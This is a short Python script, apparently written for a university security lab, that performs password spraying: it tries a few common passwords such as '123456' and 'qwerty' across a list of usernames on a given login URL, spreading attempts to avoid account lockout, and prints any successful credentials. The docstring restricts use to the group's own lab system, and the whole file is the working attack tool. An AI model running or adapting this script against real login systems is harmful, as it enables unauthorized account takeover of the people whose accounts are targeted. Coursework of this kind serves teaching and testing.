#!/usr/bin/env python3
"""
A-03 (ทางเลือก 1): Password Spraying - ใช้รหัสผ่านยอดนิยมไม่กี่คำ ลองกับผู้ใช้หลายคน
ต่างจาก Dictionary Attack ตรงที่กระจายการลองไปหลายบัญชี เพื่อเลี่ยงการล็อกบัญชีใดบัญชีหนึ่ง
ตัวอย่าง:
  python password_spraying.py --url http://192.168.1.10/Login1 --users user1,alice,bob --passwords 123456,password,qwerty
ใช้เฉพาะระบบ Lab ของกลุ่มตัวเองเท่านั้น
"""
import argparse
import time
from lab_common import new_session, try_login


def main() -> None:
    ap = argparse.ArgumentParser(description="Password Spraying สำหรับ Lab Grp2")
    ap.add_argument("--url", required=True)
    ap.add_argument("--users", required=True, help="รายชื่อผู้ใช้คั่นด้วย comma")
    ap.add_argument("--passwords", default="123456,password,qwerty,letmein,password123,football")
    ap.add_argument("--delay", type=float, default=0.0)
    args = ap.parse_args()

    users = [u.strip() for u in args.users.split(",") if u.strip()]
    passwords = [p.strip() for p in args.passwords.split(",") if p.strip()]
    print(f"[*] Target: {args.url} | Users: {users} | Passwords per user: {passwords}")

    start = time.time()
    attempts = 0
    found = []
    for password in passwords:  # วนรหัสผ่านรอบนอก = หัวใจของ Spraying
        for user in users:
            attempts += 1
            result = try_login(new_session(), args.url, user, password)
            print(f"[{attempts}] {user}:{password} -> {result}")
            if result == "SUCCESS":
                found.append((user, password))
            if args.delay:
                time.sleep(args.delay)

    elapsed = time.time() - start
    print(f"[*] Summary: attempts={attempts} time={elapsed:.2f}s")
    if found:
        for user, password in found:
            print(f"[+] SPRAY HIT! username={user} password={password}")
    else:
        print("[-] FAILED: ไม่มีบัญชีใดใช้รหัสผ่านในชุดที่ลอง")


if __name__ == "__main__":
    main()
